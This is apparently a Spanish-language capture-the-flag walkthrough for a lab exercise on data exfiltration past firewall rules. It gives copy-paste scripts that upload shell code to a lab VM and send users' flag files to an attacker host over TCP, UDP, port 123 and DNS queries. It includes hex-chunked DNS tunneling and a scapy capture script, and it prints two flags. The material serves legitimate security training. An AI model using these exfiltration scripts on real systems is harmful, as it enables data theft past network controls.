# G2 - Exfiltration

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Necesita la VM (`10.168.192.7`) y que Kali escuche en su propia IP (`KALI_IP` abajo, ajustar
> a la IP real de tu Kali en la red del lab). El ejercicio 5 ya lo pude decodificar sin tocar
> nada en vivo (dejo el flag), el resto hay que capturarlo en el momento.
>
> 📍 **Todo este archivo corre en Kali** — los bloques "escuchar" corren en tu propia
> terminal de Kali; los `ex.sh` que empiezan con `cat >` también se *crean* en Kali, pero su
> contenido es el script que termina ejecutándose **en la VM** (lo sube el `httpx` de abajo).

**Antes de arrancar**, confirmá tu IP real de Kali en la red del lab — todos los `ex.sh` de abajo
tienen `KALI_IP="10.168.192.2"` hardcodeado como ejemplo, pero si tu IP real es otra, el `nc`
que corre en la VM nunca te va a encontrar (y vas a ver timeouts sin ningún error claro):

```bash
ip addr show | grep "inet " | grep -v 127.0.0.1
```

Si lo que te tira ahí no es `10.168.192.2`, reemplazá `KALI_IP` en cada `ex.sh` de este archivo
por tu IP real antes de copiarlo.

---

## 1. Call Home (TCP directo)

```bash
# En Kali: escuchar
nc -lvnp 4444 | tee alice_flag.txt
```

```bash
# Script a subir, corre en la VM
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT="4444"
nc -w 3 "$KALI_IP" "$KALI_PORT" < /home/alice/alice_flag
EOF

httpx -m POST -d user 'alice' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 2. Weak Firewall (puerto 80)

**Flag: `seclab{Th3 aDMiN DID nOt dOuBLE cHEcK wha7 Cha7GpT Gav3 Him!}`**

**Importante el orden**: levantar el listener de Kali ANTES de mandar el `httpx`. Si lo mandás
primero, el server ejecuta el script, intenta conectarse a tu Kali en el puerto 80, no te
encuentra escuchando, y el POST se cuelga hasta el timeout (`ReadTimeout: timed out`).

```bash
nc -lvnp 80
```

📍 **En otra pestaña de Kali**, con el `nc` de arriba ya corriendo:

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=80
nc -w 3 "$KALI_IP" "$KALI_PORT" < /home/bob/bob_flag
EOF

httpx -m POST -d user 'bob' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

> Confirmado en vivo: este script **tal cual** (sin forzar ningún puerto de origen) funciona —
> la conexión sale con un puerto efímero random y el firewall la deja pasar igual. Si en tu
> primer intento te da `ReadTimeout: timed out` con el listener ya arriba y la IP confirmada
> correcta, probablemente sea solo un hiccup transitorio del lab — reintentá una vez más antes
> de sospechar de un problema real.

---

## 3. Forgotten (UDP)

**Flag: `seclab{SOM30nE ForGo7 To bLock UDP t00}`**

📍 **Primero el listener, sin salir todavía** (`nc -u -l -p` sin `-v` no imprime nada, pero ya
está escuchando — no es que se cuelgue):

```bash
nc -u -l -p 4444
```

**Antes de subir nada**, si venís con `ReadTimeout`/`ConnectTimeout` alternados (no siempre el
mismo error), puede ser que el problema no sea el script sino la conexión TCP de `httpx` contra
el puerto 80 de la VM. Confirmá IP/ruta y conectividad real:

```bash
ip -br -4 addr
ip route get 10.168.192.7
nc -vz -w 3 10.168.192.7 80
```

- `ip route get` te tiene que mostrar `src 10.168.192.2` (tu `KALI_IP` real) — si da otra IP,
  reemplazala en todos los `ex.sh` de este archivo.
- Si `nc -vz` conecta (`succeeded!` / `open`), hay comunicación HTTP con la VM y el problema está
  del lado del servicio que ejecuta el script en la VM (puede tardar/reiniciar intermitentemente —
  reintentar varias veces seguidas). Si da timeout, el problema es de red/ruta antes de llegar a
  mandar el script, no del script en sí.

> **Confirmado en vivo: `nc -vz -w 3 10.168.192.7 80` da `Connection timed out`** — el puerto 80 de
> la VM no responde en absoluto a nivel TCP. Esto NO es un problema de Kali ni del script: en el
> ejercicio 2 (Weak Firewall) ese mismo puerto 80 de esa misma VM respondió sin problema más
> temprano en esta sesión. Que ahora ni siquiera abra la conexión significa que la instancia de la
> VM se cayó, se reinició, o el scenario de seclab expiró — no que haya algo mal en tu red o en
> `ex.sh`. Revisá en la página de seclab que el scenario siga **"running"** (si se reinició capaz
> hasta cambió de IP) y, si hace falta, reiniciá/relanzá la instancia desde ahí antes de reintentar
> cualquier `httpx` de este archivo.
>
> **Causa real confirmada (log de consola de la VM)**: al reiniciar el scenario aparecen mensajes
> `watchdog: BUG: soft lockup - CPU#N stuck for Ns!` apuntando a `containerd-shim` — es el kernel
> del host avisando que una CPU estuvo bloqueada decenas/cientos de segundos. Es sobrecarga de la
> infraestructura del lab (el host que corre los contenedores de seclab), no algo relacionado con
> Kali, con `ex.sh`, ni con UDP vs TCP. Mientras el scenario esté recién reiniciado (`Scenario ...
> ready. Happy hacking!` reciente en el log) va a andar mejor; si vuelve a congelarse, reiniciar el
> scenario de nuevo desde la página es la única solución real.

📍 **En otra pestaña**, con el listener de arriba ya corriendo:

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=4444
nc -u -w 3 "$KALI_IP" "$KALI_PORT" < /home/charlie/charlie_flag
EOF

httpx -m POST -d user 'charlie' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80
```

> Si con el listener confirmado corriendo (`sudo lsof -i :4444` muestra el proceso `nc` ahí) esto
> da `ReadTimeout: timed out` en **varios** intentos seguidos (no un hiccup aislado), el problema
> probablemente es que `nc -u -w 3` tarda más en cerrarse de lo que espera el cliente `httpx` —
> algunas implementaciones de `nc` en modo UDP no cierran apenas termina de mandar el archivo.
> Reemplazar el `nc` por un socket Python que manda el archivo en un solo `sendto()` y cierra al
> toque evita ese problema:
>
> ```bash
> cat > ex.sh << 'EOF'
> #!/bin/sh
> python3 - << 'PY'
> import socket
> with open("/home/charlie/charlie_flag", "rb") as f:
>     data = f.read()
> s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
> s.sendto(data, ("10.168.192.2", 4444))
> s.close()
> PY
> EOF
>
> httpx -m POST -d user 'charlie' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80
> ```
>
> También agregá `-w0` a `base64` (sin eso puede meter saltos de línea en el valor del form y
> romper el POST). Si después de confirmar IP/ruta/conectividad y usar `-w0` seguís alternando
> `ReadTimeout`/`ConnectTimeout`, probablemente no es nada que puedas arreglar desde Kali — es el
> servicio de la VM que ejecuta los scripts colgándose/reiniciando intermitentemente. Reintentar
> en loop suele destrabarlo:
>
> ```bash
> for i in 1 2 3 4 5; do
>   httpx -m POST -d user 'charlie' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80 && break
>   echo "intento $i fallo, reintentando en 3s..."
>   sleep 3
> done
> ```

---

## 4. What Time Is (puerto NTP 123)

```bash
nc -u -l -p 123
```

```bash
cat > ex.sh << 'EOF'
#!/bin/sh
KALI_IP="10.168.192.2"
KALI_PORT=123
nc -u -w 3 "$KALI_IP" "$KALI_PORT" < /home/darleen/darleen_flag
EOF

httpx -m POST -d user 'darleen' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

---

## 5. Flag.com (exfiltración por DNS)

> El admin bloqueó todo puerto TCP y UDP (inbound y outbound) salvo el saliente de DNS, y además
> puso un analizador de tráfico en capa L4: si mandás algo que no sea estrictamente una query DNS
> (`dig`/`nslookup` con el flag en base64 en el nombre), el firewall lo bloquea igual aunque vaya
> por el puerto correcto. No hace falta montar un name server real en Kali — un `nc` escuchando en
> el puerto UDP de DNS alcanza para recibir las queries.
>
> **El flag es por-instancia y se randomiza** — el que estaba antes acá (tomado de un write-up de
> referencia) no sirve para tu instancia. Hay que capturarlo en vivo: primero probá `ex.sh` local
> en Kali (el tip de la consigna) para confirmar que el script arma bien las queries antes de
> subirlo a la VM.

El flag suele entrar entero en una sola etiqueta DNS (límite 63 caracteres), así que no hace
falta fragmentarlo: un solo `dig` con el flag en base64 como subdominio alcanza. Un solo script
levanta el listener, sube y ejecuta `ex.sh` en la VM, y decodifica solo lo que capturó:

**Paso 0 — probar local primero** (como pide el tip de la consigna):

```bash
cat > /tmp/g2_flagcom_local_test.sh << 'EOF'
#!/bin/bash
set -e
echo -n "TEST-FLAG-12345" > /tmp/prueba_flag

: > /tmp/dns_capture_test.txt
sudo nc -lvnup 53 >> /tmp/dns_capture_test.txt 2>&1 &
NC_PID=$!
sleep 1

FLAG=$(cat /tmp/prueba_flag | base64 | tr -d '=\n')
dig @127.0.0.1 "${FLAG}.exfil.test" >/dev/null 2>&1 || true

sleep 1
sudo kill "$NC_PID" 2>/dev/null || true
sleep 1

B64=$(grep -oE '[A-Za-z0-9+/=]+\.exfil\.test' /tmp/dns_capture_test.txt | head -1 | sed 's/\.exfil\.test$//')
if [ -z "$B64" ]; then
  echo "No encontre la query -- revisar a mano:"
  cat /tmp/dns_capture_test.txt
  exit 1
fi
echo "Capturado: $B64"
echo "Decodificado:"
echo "$B64" | base64 -d
echo
EOF
chmod +x /tmp/g2_flagcom_local_test.sh
/tmp/g2_flagcom_local_test.sh
```

Si eso imprime `TEST-FLAG-12345`, el mecanismo anda — pasar al real contra la VM:

```bash
cat > /tmp/g2_flagcom.sh << 'EOF'
#!/bin/bash
set -e
sudo -v

: > /tmp/dns_capture.txt
sudo nc -lvnup 53 >> /tmp/dns_capture.txt 2>&1 &
NC_PID=$!
sleep 1

cat > ex.sh << 'SCRIPT'
#!/bin/sh
FLAG=$(cat /home/eve/eve_flag | base64 | tr -d '=\n')
dig @10.168.192.2 "${FLAG}.exfil.com"
SCRIPT
chmod +x ex.sh

httpx -m POST -d user 'eve' -d script "$(base64 -w0 ex.sh)" http://10.168.192.7:80

sleep 3
sudo kill "$NC_PID" 2>/dev/null || true
sleep 1

B64=$(grep -oE '[A-Za-z0-9+/=]+\.exfil\.com' /tmp/dns_capture.txt | head -1 | sed 's/\.exfil\.com$//')
if [ -z "$B64" ]; then
  echo "No encontre la query en /tmp/dns_capture.txt -- revisar a mano:"
  cat /tmp/dns_capture.txt
  exit 1
fi
echo "Capturado: $B64"
echo "Decodificado:"
echo "$B64" | base64 -d
echo
EOF
chmod +x /tmp/g2_flagcom.sh
/tmp/g2_flagcom.sh
```

> `sudo -v` al principio pide la contraseña una sola vez (para que `sudo nc` de fondo y `sudo kill`
> no se cuelguen esperando input). Si el `grep` no encuentra nada, revisar `/tmp/dns_capture.txt`
> a mano — puede que `nc` haya mostrado la query con otro formato de línea.
>
> Igual que en el ejercicio 3: si el scenario viene de un soft lockup / recién reiniciado, puede
> fallar con timeout sin que sea culpa del script — reintentar o esperar a que la VM se estabilice.

> **Alternativa si el flag no entra en una sola etiqueta** (más de ~63 caracteres en base64): hay
> un script con `scapy` que fragmenta en varias queries con sufijo `.tmp` y las reordena
> automáticamente — ver el ejercicio 6 (Chop Chop) más abajo, que ya resuelve ese caso.

---

## 6. Chop Chop (igual, con más datos por query)

Acá el flag no entra en una sola etiqueta DNS, así que hay que fragmentarlo en varias queries con
sufijo `.tmp` y reordenarlas — un script con `scapy` hace todo eso solo (junta los labels antes
del `.tmp` de cada query, sin importar si vienen en uno o dos fragmentos, y decodifica):

```bash
cat > /tmp/g2_dns_capture.py << 'EOF'
from scapy.all import sniff, DNSQR

parts = {}

def handle(pkt):
    if pkt.haslayer(DNSQR):
        qname = pkt[DNSQR].qname.decode(errors="replace").rstrip(".")
        labels = qname.split(".")
        if not labels or labels[-1] != "tmp":
            return  # ruido de fondo (DNS normal del sistema), no es nuestra exfiltración
        labels = labels[:-1]
        parts[pkt.time] = "".join(labels)
        print("query:", qname)

print("Escuchando UDP/53... (lanza ahora el httpx de abajo en otra terminal)")
sniff(filter="udp port 53", prn=handle, timeout=30)

hexstr = "".join(parts[t] for t in sorted(parts))
print("\nhex concatenado:", hexstr)
try:
    print("decodificado:", bytes.fromhex(hexstr).decode(errors="replace"))
except ValueError as e:
    print("no se pudo decodear directo, revisar manualmente:", e)
EOF
sudo python3 /tmp/g2_dns_capture.py
```

Si falta `scapy`: `sudo apt install -y python3-scapy`.

```bash
cat > ex.sh << 'EOF'
#!/usr/bin/env bash
KALI_IP="10.168.192.2"
KALI_PORT=53

ENC=$(hexdump -ve '1/1 "%02x"' /home/finn/finn_flag)

echo "$ENC" | fold -w 126 | while read -r CHUNK; do
  P1=${CHUNK:0:63}
  P2=${CHUNK:63:63}
  if [ -n "$P2" ]; then
    QNAME="${P1}.${P2}.tmp."
  else
    QNAME="${P1}.tmp."
  fi
  dig +notcp +nosearch +retry=0 +time=1 @"$KALI_IP" -p "$KALI_PORT" "$QNAME" A >/dev/null 2>&1
done
EOF

httpx -m POST -d user 'finn' -d script "$(base64 ex.sh)" http://10.168.192.7:80
```

```bash
echo "<hex_completo_concatenado>" | xxd -r -p
```
